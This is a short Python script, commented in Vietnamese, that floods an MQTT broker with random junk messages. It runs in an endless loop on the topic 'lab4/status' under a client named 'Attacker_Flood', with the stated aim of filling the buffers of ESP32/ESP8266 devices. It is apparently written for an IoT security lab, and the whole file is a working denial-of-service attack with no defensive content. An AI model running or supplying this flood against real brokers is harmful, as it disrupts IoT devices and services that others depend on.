import paho.mqtt.client as mqtt
import time
import random

# Cấu hình giống với ESP32/ESP8266
MQTT_BROKER = "BROKER_ADDR_IP"
MQTT_PORT = 1883
# Topic mà ESP đang lắng nghe hoặc publish
TARGET_TOPIC = "lab4/status"
client = mqtt.Client(mqtt.CallbackAPIVersion.VERSION1, "Attacker_Flood")

try:
    client.connect(MQTT_BROKER, MQTT_PORT)
    print(f"Đang bắt đầu tấn công Flood vào {MQTT_BROKER}...")
    count = 0
    while True:
    # Tạo dữ liệu rác ngẫu nhiên để làm đầy bộ nhớ đệm
        fake_data = "ATTACK_" + str(random.getrandbits(128))
        client.publish(TARGET_TOPIC, fake_data, qos=0)

        count += 1
        if count % 100 == 0:
            print(f"Đã gửi {count} tin nhắn rác...")

except KeyboardInterrupt:
    print("Dừng tấn công.")

client.disconnect()